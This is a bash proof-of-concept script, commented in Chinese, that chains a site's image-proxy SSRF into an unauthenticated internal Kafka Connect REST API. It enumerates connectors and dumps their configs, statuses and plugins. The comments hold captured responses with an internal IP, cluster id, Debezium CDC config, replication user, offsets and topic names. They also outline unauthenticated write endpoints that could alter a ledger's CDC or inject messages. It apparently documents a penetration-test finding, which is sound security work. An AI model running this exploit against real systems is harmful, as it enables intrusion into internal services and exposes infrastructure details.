#!/usr/bin/env bash
# Kafka Connect REST 8083 未授权访问 —— 经站点 SSRF 跳板匿名只读取证
# 用法: BASE=https://target.example CONNECT=http://connect-api.kafka.svc.cluster.local:8083 bash kafka_connect_rest_unauth_via_ssrf.sh
# 也可 CONNECT=http://10.3.100.121:8083 直打 worker Pod（两条路径等价，本例两处均实测可达）
set -u
BASE="${BASE:?站点根 URL，如 https://target.example}"
CONNECT="${CONNECT:?内网 Kafka Connect REST，如 http://connect-api.kafka.svc.cluster.local:8083}"
PROXY_PATH="${PROXY_PATH:-/cdn/images}"   # SSRF 入口: ${BASE}${PROXY_PATH}/<rand16hex>/?url=<URL>

rnd() { openssl rand -hex 8; }             # 每次换 hash，绕开 md5(url) 缓存

ssrf() {  # ssrf <内网URL> <输出文件>
  curl -sS --noproxy '*' -G --data-urlencode "url=$1" \
       -o "$2" -w 'HTTP %{http_code} %{size_download}B\n' \
       "${BASE}${PROXY_PATH}/$(rnd)/"
}

echo '[1] 枚举 connectors'
ssrf "${CONNECT}/connectors" connectors.json
cat connectors.json; echo

echo '[2] 逐个读 config'
for c in $(python3 -c 'import json,sys;print("\n".join(json.load(open("connectors.json"))))' 2>/dev/null); do
  echo "--- $c config"
  ssrf "${CONNECT}/connectors/${c}/config" "cfg_${c}.json"
  cat "cfg_${c}.json"; echo
  echo "--- $c status"
  ssrf "${CONNECT}/connectors/${c}/status" "st_${c}.json"
  cat "st_${c}.json"; echo
done

echo '[3] 版本与可用插件'
ssrf "${CONNECT}/" connector_root.json;          cat connector_root.json; echo
ssrf "${CONNECT}/connector-plugins" plugins.json; cat plugins.json; echo

echo '[4] 假阳性对照（不存在的主机应返回站点自身 404 页，而非 JSON）'
ssrf "http://no-such-host.invalid:8083/connectors" control.out
head -c 200 control.out; echo

# 判据：
#  [1] 200 + ["<connector>"]                         -> REST 无认证且 SSRF 可达
#  [2] 200 + {"connector.class":...}                  -> 生产 CDC 配置泄露（DB 用户/复制槽/publication/表白名单/路由）
#       {"connector":{"state":"RUNNING"},"type":"source"} -> 暴露面在生产实际生效
#  [3] {"version":"4.1.0"} / connector-plugins 数组    -> 版本与插件（Debezium PostgresConnector）
#  [4] control.out 是站点 404 页面而非 JSON             -> 排除“任意 URL 都回 200”的假阳性
#
# 红线：只做 GET。PUT/POST/DELETE /connectors、/pause、/resume、/restart 会改写生产 CDC，不要碰。
#
# ────────────────────────────────────────────────────────────────
# 附：khafka 命名空间 worker Pod 直连路径（finding 505 实测回显）
#   GET /connectors
#     -> 200 ["ledger-outbox"]
#   GET /connectors/ledger-outbox/status
#     -> 200 {"name":"ledger-outbox","connector":{"state":"RUNNING","worker_id":"...connect-0...kafka.svc:8083","version":"3.6.3.Final"},"tasks":[{"id":0,"state":"RUNNING"}],"type":"source"}
#   GET /connectors/ledger-outbox/config   (2292B，节选)
#     {
#       "connector.class":"io.debezium.connector.postgresql.PostgresConnector",
#       "database.hostname":"${env:LEDGER_DB_HOST}",
#       "database.dbname":"${env:LEDGER_DB_NAME}",
#       "database.user":"ledger_replication",
#       "database.password":"${env:LEDGER_REPLICATION_PASSWORD}",
#       "database.port":"5432",
#       "database.sslmode":"verify-full",
#       "database.sslrootcert":"/mnt/tiltrips-ledger-database-ca/ca.pem",
#       "slot.name":"ledger_outbox_slot",
#       "publication.name":"ledger_outbox_pub",
#       "table.include.list":"ledger\\.event_outbox,ledger\\.compat_outbox,ledger\\.debezium_heartbeat,migration\\.live_compat_event",
#       "transforms.outbox.route.topic.replacement":"tiltrips-ledger.${routedByValue}"
#     }
#   GET /connector-plugins
#     -> 200 [{"class":"io.debezium.connector.postgresql.PostgresConnector","type":"source","version":"3.6.3.Final"}]
#
# 写面：PUT /connectors/{name}/resume|pause|config、POST /connectors、DELETE 同样未鉴权（本次未触发）。
# 影响：Connect worker 以自身 principal 向 Kafka 生产，通常不受 User:ANONYMOUS 无 WRITE 的 ACL 限制；
#       新建 source connector 可改写账本 CDC，新建 sink/其他 connector 可向任意 topic 注入消息。
#
# ────────────────────────────────────────────────────────────────
# finding 523 追加回显（2026-11-08 13:00 UTC，worker i17683，产物 data/tasks/61/i17683/b_kconn_*.out）
#   GET http://10.3.100.121:8083/
#     -> 200 91B {"version":"4.1.0","commit":"13f70256db3c994c","kafka_cluster_id":"yUlKeyxmQaCr89ylN8k_Og"}
#   GET /connectors/ledger-outbox/offsets        -> 200 {"lsn_proc":1972213466528}   # 当前 CDC 位点
#   GET /connectors/ledger-outbox/topics         -> 200 ["__debezium-heartbeat.ledger-cdc",
#                                                        "tiltrips-ledger.transaction-changed",
#                                                        "tiltrips-ledger.ledger.transaction.v1"]
#   阴性对照：不带 url 参数的代理路径 -> 404 品牌页；/connectors/{不存在} -> 404，证明上述 200 为真实服务端返回。
